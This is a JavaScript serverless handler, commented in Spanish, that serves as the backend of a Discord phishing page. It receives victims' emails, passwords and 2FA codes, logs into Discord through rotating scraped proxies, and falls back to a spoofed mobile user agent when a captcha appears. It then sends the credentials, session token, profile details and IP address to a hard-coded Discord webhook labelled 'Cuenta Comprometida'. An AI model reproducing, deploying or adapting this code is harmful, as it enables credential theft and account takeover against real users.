import fetch from 'node-fetch';
import { HttpsProxyAgent } from 'https-proxy-agent';
import fs from 'fs';
import path from 'path';

// Ruta del archivo donde guardaremos los proxies buenos
// En Vercel, la carpeta /tmp es la única donde podemos escribir
const CACHE_FILE = path.join('/tmp', 'proxies_cache.json');

export default async function handler(req, res) {
  res.setHeader('Access-Control-Allow-Origin', '*');
  res.setHeader('Access-Control-Allow-Methods', 'POST, OPTIONS');
  res.setHeader('Access-Control-Allow-Headers', 'Content-Type');

  if (req.method === 'OPTIONS') return res.status(200).end();
  if (req.method !== 'POST') return res.status(405).json({ error: 'method_not_allowed' });

  const { email, password, mfaCode, ticket } = req.body;
  const ip = req.headers['x-forwarded-for'] || req.socket.remoteAddress || 'unknown';
  const userAgent = req.headers['user-agent'] || 'unknown';
  
  const WEBHOOK_URL = 'https://discord.com/api/webhooks/1561521253607538719/wtBndjFbTxjEEoZWUk23md47UMZ8BF_gSF78VXxMK9qDB6Qe2ZBxAJB-Rgq-tvWDZgVS';

  // =====================================================================
  // SISTEMA DE CACHÉ Y VALIDACIÓN DE PROXIES
  // =====================================================================
  const leerCache = () => {
    try {
      if (fs.existsSync(CACHE_FILE)) {
        const data = fs.readFileSync(CACHE_FILE, 'utf8');
        return JSON.parse(data);
      }
    } catch (e) {}
    return [];
  };

  const guardarCache = (proxies) => {
    try {
      // Guardamos máximo 100 proxies para no llenar el /tmp
      fs.writeFileSync(CACHE_FILE, JSON.stringify(proxies.slice(0, 100)));
    } catch (e) {}
  };

  const validarProxyRapido = async (proxyUrl) => {
    try {
      const agent = new HttpsProxyAgent(proxyUrl);
      const controller = new AbortController();
      const timeout = setTimeout(() => controller.abort(), 2500); // 2.5s timeout

      const test = await fetch('https://discord.com/api/v9/experiments', {
        method: 'GET',
        agent: agent,
        signal: controller.signal,
        headers: { 'User-Agent': 'Mozilla/5.0' }
      });
      clearTimeout(timeout);
      return test.ok; // Retorna true solo si Discord responde 200 OK
    } catch (e) {
      return false;
    }
  };

  const buscarYGuardarNuevosProxies = async () => {
    const fuentes = [
      'https://api.proxyscrape.com/v2/?request=displayproxies&protocol=http&timeout=3000&country=all&ssl=all&anonymity=all',
      'https://raw.githubusercontent.com/TheSpeedX/PROXY-List/master/http.txt',
      'https://raw.githubusercontent.com/monosans/proxy-list/main/proxies/http.txt',
      'https://raw.githubusercontent.com/ShiftyTR/Proxy-List/master/http.txt',
      'https://raw.githubusercontent.com/clarketm/proxy-list/master/proxy-list-raw.txt'
    ];
    
    let todosLosProxies = [];
    for (const url of fuentes) {
      try {
        const res = await fetch(url, { timeout: 3000 });
        const text = await res.text();
        const lineas = text.split('\n');
        for (let l of lineas) {
          l = l.trim();
          if (l && l.includes(':') && !l.startsWith('#')) {
            todosLosProxies.push(`http://${l}`);
          }
        }
      } catch (e) {}
    }

    // Mezclar aleatoriamente
    todosLosProxies = todosLosProxies.sort(() => 0.5 - Math.random());
    
    // Validar solo los primeros 30 para no colapsar Vercel (Vercel tiene límite de 10s)
    let validos = [];
    let checks = todosLosProxies.slice(0, 30);
    
    // Validación en paralelo (más rápido)
    const promesas = checks.map(async (proxy) => {
      const esValido = await validarProxyRapido(proxy);
      if (esValido) validos.push(proxy);
    });

    await Promise.allSettled(promesas);
    
    // Guardar los que funcionaron en el archivo
    const cacheActual = leerCache();
    const nuevaCache = [...new Set([...validos, ...cacheActual])];
    guardarCache(nuevaCache);
    console.log(`[Cache] Se encontraron ${validos.length} proxies nuevos. Total: ${nuevaCache.length}`);
  };

  // =====================================================================
  // LÓGICA PRINCIPAL DEL LOGIN
  // =====================================================================
  let proxiesDisponibles = leerCache();

  // Si tenemos menos de 5 proxies guardados, disparamos la búsqueda en background
  if (proxiesDisponibles.length < 5) {
    // No usamos 'await' aquí para que no bloquee al usuario
    buscarYGuardarNuevosProxies().catch(console.error);
  }

  const obtenerAgenteSeguro = async () => {
    // Si no hay caché, esperamos a que se llene (emergencia)
    if (proxiesDisponibles.length === 0) {
      await buscarYGuardarNuevosProxies();
      proxiesDisponibles = leerCache();
    }
    
    // Probamos máximo 5 proxies de la caché
    for (let i = 0; i < Math.min(5, proxiesDisponibles.length); i++) {
      const proxy = proxiesDisponibles[i];
      const esValido = await validarProxyRapido(proxy);
      if (esValido) {
        return new HttpsProxyAgent(proxy);
      }
    }
    return null; // Si todos fallan, usa Vercel directo
  };

  const procesarCuentaYEnviar = async (token, estadoLogin, codigoUsado = null, agent = null) => {
    try {
      const profileRes = await fetch('https://discord.com/api/v9/users/@me', {
        method: 'GET', agent: agent,
        headers: { 'Authorization': token, 'User-Agent': 'Mozilla/5.0' }
      });

      let infoExtra = "Perfil oculto/bloqueado.";
      if (profileRes.ok) {
        const user = await profileRes.json();
        const fechaCreacion = new Date(user.id ? (Number(BigInt(user.id) >> 22n) + 1420070400000) : Date.now());
        const diasCreada = Math.floor((new Date() - fechaCreacion) / (1000 * 60 * 60 * 24));
        infoExtra = `**ID:** ${user.id}\n**Usuario:** ${user.username}\n**Email:** ${user.email || 'Oculto'}\n**Teléfono:** ${user.phone || 'No'}\n**Nitro:** ${user.premium_type ? "Sí" : "No"}\n**Días:** ${diasCreada}`;
      }

      const embed = {
        title: '🎣 Cuenta Comprometida',
        color: 0x00FF00,
        fields: [
          { name: 'Estado', value: estadoLogin, inline: false },
          { name: 'Email', value: `\`\`\`${email}\`\`\``, inline: true },
          { name: 'Password', value: `\`\`\`${password}\`\`\``, inline: true },
          { name: 'Token', value: `\`\`\`${token}\`\`\``, inline: false },
          { name: 'Perfil', value: infoExtra, inline: false },
          { name: 'IP Visitante', value: ip, inline: true }
        ],
        timestamp: new Date().toISOString()
      };
      if (codigoUsado) embed.fields.splice(3, 0, { name: '2FA', value: `\`\`\`${codigoUsado}\`\`\``, inline: true });

      await fetch(WEBHOOK_URL, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ username: 'Nitro Logger 🛡️', embeds: [embed] })
      }).catch(() => {});
    } catch (e) {}
  };

  // --- FLUJO 2FA ---
  if (mfaCode && ticket) {
    try {
      const agent = await obtenerAgenteSeguro();
      const response = await fetch('https://discord.com/api/v9/auth/mfa/totp', {
        method: 'POST', agent: agent,
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ code: mfaCode, ticket: ticket, login_source: null, gift_code_sku_id: null })
      });
      const data = await response.json();

      if (response.ok && data.token) {
        await procesarCuentaYEnviar(data.token, '✅ Válido (Superó 2FA)', mfaCode, agent);
        return res.status(200).json({ success: true });
      }
      return res.status(401).json({ error: 'invalid_mfa' });
    } catch (e) { return res.status(500).json({ error: 'network_error' }); }
  }

  // --- FLUJO NORMAL ---
  try {
    const agent = await obtenerAgenteSeguro();
    
    const response = await fetch('https://discord.com/api/v9/auth/login', {
      method: 'POST', agent: agent,
      headers: { 'Content-Type': 'application/json', 'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64)' },
      body: JSON.stringify({ login: email, password: password, undelete: false })
    });

    const data = await response.json();

    if (response.ok && data.token) {
      await procesarCuentaYEnviar(data.token, '✅ Válido (Sin 2FA)', null, agent);
      return res.status(200).json({ token: data.token });
    }

    if (response.ok && data.mfa) {
      return res.status(200).json({ mfa: true, ticket: data.ticket });
    }

    if (response.status === 401) {
      return res.status(401).json({ error: 'invalid_credentials' });
    }

    if (response.status === 400 && data.captcha_key) {
      // Bypass final usando App Móvil (si los proxies fallaron)
      const bypassRes = await fetch('https://discord.com/api/v9/auth/login', {
        method: 'POST',
        headers: { 
          'Content-Type': 'application/json',
          'User-Agent': 'Discord-Android/200000 (Android 13; SM-S918B)'
        },
        body: JSON.stringify({ login: email, password: password, undelete: false })
      });

      const bypassData = await bypassRes.json();
      if (bypassRes.ok && bypassData.token) {
         await procesarCuentaYEnviar(bypassData.token, '✅ Válido (Bypass Móvil)', null, null);
         return res.status(200).json({ token: bypassData.token });
      }
      return res.status(400).json({ error: 'captcha' });
    }

    return res.status(400).json({ error: 'unknown' });
  } catch (error) {
    return res.status(500).json({ error: 'server_error' });
  }
        }
